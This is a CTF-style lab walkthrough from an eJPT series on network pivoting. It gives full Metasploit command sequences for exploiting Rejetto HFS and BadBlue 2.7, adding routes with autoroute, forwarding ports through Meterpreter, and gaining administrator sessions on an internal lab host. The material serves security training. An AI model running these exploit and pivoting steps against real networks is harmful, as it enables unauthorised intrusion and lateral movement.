---
title: "PIVOTING"
published: 2026-12-25
description: "PIVOTING"
tags: [CTF, Pivoting]
category: CTF
---

Hey everyone! Welcome back to another walkthrough in my eJPT series. Today, we are looking at **Pivoting** using one compromised machine as a stepping stone to reach another internal target on the network.

**Step 1: Checking Target Reachability with Ping**

I started by testing connectivity to both target machines using `ping`.

ping -c 3 demo1.ine.local

ping -c 3 demo2.ine.local

**Command & Flags Explained:**

- `ping`**:** Checks if a host is reachable over the network.
- `-c 3`**:** Sends only 3 ICMP packets instead of pinging endlessly.

**Results:**

- `demo1.ine.local` (`10.5.31.139`) responded and is reachable.
- `demo2.ine.local` (`10.5.25.64`) did not respond, meaning it is isolated on an internal network and requires pivoting.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/d0a7d24d-817f-4b9a-9808-0ed52f4fac45.png)

**Step 2: Scanning** `demo1.ine.local` **with Nmap**

Next, I scanned port 80 on `demo1.ine.local` to identify the web service running on it.

nmap -sV -p80 demo1.ine.local

**Results:**

- **Port 80 (HTTP):** Running **HttpFileServer httpd 2.3** (Rejetto HFS) on Windows.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/aa96fce6-9fab-4841-bdea-ed86f2eb036c.png)

**Step 3: Exploiting Rejetto HFS with Metasploit**

Inside `msfconsole`, I searched for an exploit matching **Rejetto** and selected the Remote Command Execution module.

search rejetto

use exploit/windows/http/rejetto_hfs_exec

set rhosts demo1.ine.local

run

**Commands & Options Explained:**

- `search rejetto`**:** Searches Metasploit for modules related to Rejetto HFS.
- `set rhosts`**:** Sets the target host (`demo1.ine.local`).
- `run`**:** Launches the exploit to gain a Meterpreter session.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/1c6ff3bb-55f7-4624-8e0f-e3c94700ea56.png)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/b32047ec-a46e-499d-bbfe-50278724aeaa.png)

**Step 4: Post Exploitation & Checking Network Interfaces**

Once the Meterpreter session opened, I gathered basic system and network details.

sysinfo

getuid

ifconfig

**Commands Explained:**

- `sysinfo`**:** Shows the target's OS, architecture and computer name (`Windows Server 2012 R2`).
- `getuid`**:** Displays the current user account (`WIN-OMCNBKR66MN\Administrator`).
- `ifconfig`**:** Lists the target's network interfaces and IP addresses, revealing `10.5.31.139` with subnet mask `255.255.240.0` (`/20`).

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/c678e40e-f661-41af-9d46-81114cf47c78.png)

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/38cd08d9-803f-4806-93ef-f680f0277310.png)

**Step 5: Adding a Pivot Route with Autoroute**

To reach `demo2.ine.local` through `demo1.ine.local`, I added a network route inside Meterpreter and backgrounded the session.

run autoroute -s 10.5.31.0/20

background

**Commands Explained:**

- `run autoroute -s 10.5.31.0/20`**:** Routes traffic destined for the `10.5.31.0/20` subnet through our compromised Meterpreter session (`10.5.31.139`).
- `background`**:** Moves the active Meterpreter session to the background so we can run other Metasploit scanners or exploits through the new route.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/1a674eec-019c-417d-a0dc-ab92096fae3f.png)

With an active Meterpreter session established on our initial foothold and routing configured to reach the internal subnet, the next objective is to enumerate the secondary target (`demo2.ine.local`).

**1\. Internal TCP Port Scan**

Since external tools like Nmap cannot directly reach internal hosts, we use Metasploit’s built in TCP port scanner module routed through our compromised pivot machine.

use auxiliary/scanner/portscan/tcp

set ports 1-1000

set rhosts demo2.ine.local

run

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/e0438226-6773-4277-a14a-a2f438d3d4c8.png)

The scan resolves `demo2.ine.local` to `10.5.25.64` and reveals three open ports.

- **Port 80 (HTTP)**
- **Port 135 (MSRPC)**
- **Port 139 (NetBIOS)**

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/00fd2153-ab64-44ab-8556-1b38ee850912.png)

**Port Forwarding & Service Enumeration**

To inspect the web service running on port `80` of `10.5.25.64` using local enumeration tools, we set up a TCP relay inside our existing Meterpreter session.

portfwd add -l 1233 -p 80 -r 10.5.25.64

**What this command actually does:**

- `-l 1233` **(Local Port):** Opens port `1233` on our own attacking machine (`localhost`).
- `-r 10.5.25.64` **(Remote Host):** Specifies the internal target machine we cannot reach directly.
- `-p 80` **(Remote Port):** Targets port `80` on that internal machine.

In short, it creates a tunnel, **Attacker (**`localhost:1233`**) ➔ Pivot Host (Meterpreter) ➔ Internal Target (**`10.5.25.64:80`**)**. Any tool on our machine that connects to `localhost:1233` is transparently interacting with port `80` on `10.5.25.64`, allowing us to fingerprint the exact web service.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/90c0b31d-9b37-4bba-a7d0-e93bd32b4f49.png)

With the port forward active, we run a targeted Nmap service version scan against `localhost:1233`.

nmap -sV -p 1233 localhost

Nmap identifies the service behind port `80` as **BadBlue httpd 2.7** running on a Windows host a legacy web server known to be vulnerable to remote buffer overflow exploits.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/05e08e17-3ee5-4225-ad5d-082f99f3f353.png)

**Exploiting BadBlue 2.7**

Returning to Metasploit, we select the `badblue_passthru` exploit module targeting the internal host.

use exploit/windows/http/badblue_passthru

set PAYLOAD windows/meterpreter/bind_tcp

set RHOSTS demo2.ine.local

run

> **Why a Bind Shell?** Because `10.5.25.64` resides on an isolated internal network, it cannot initiate an outbound reverse connection back to our attacking machine. Using `windows/meterpreter/bind_tcp` instructs the target to open a listening port that Metasploit connects to through our established route.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/98f2e2a3-d0dd-4fed-a235-6123fb498160.png)

**Verifying Access & Capturing the Flag**

The exploit succeeds, granting a new Meterpreter session on the internal target. Running basic post-exploitation commands confirms full administrative control.

sysinfo

getuid

- **Computer:** `ATTACKDEFENSE` (Windows Server 2019, Build 17763)
- **User Context:** `ATTACKDEFENSE\Administrator`

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/e5e0cd12-039c-4436-942a-abebd40ca14d.png)

Finally, we navigate to the root of the `C:\` drive, list its contents, and read the flag file.

![](https://cdn.hashnode.com/uploads/covers/6afe9176ea699cf3085ebd20/e8963bb4-7a97-4094-8b79-752bfe176e45.png)
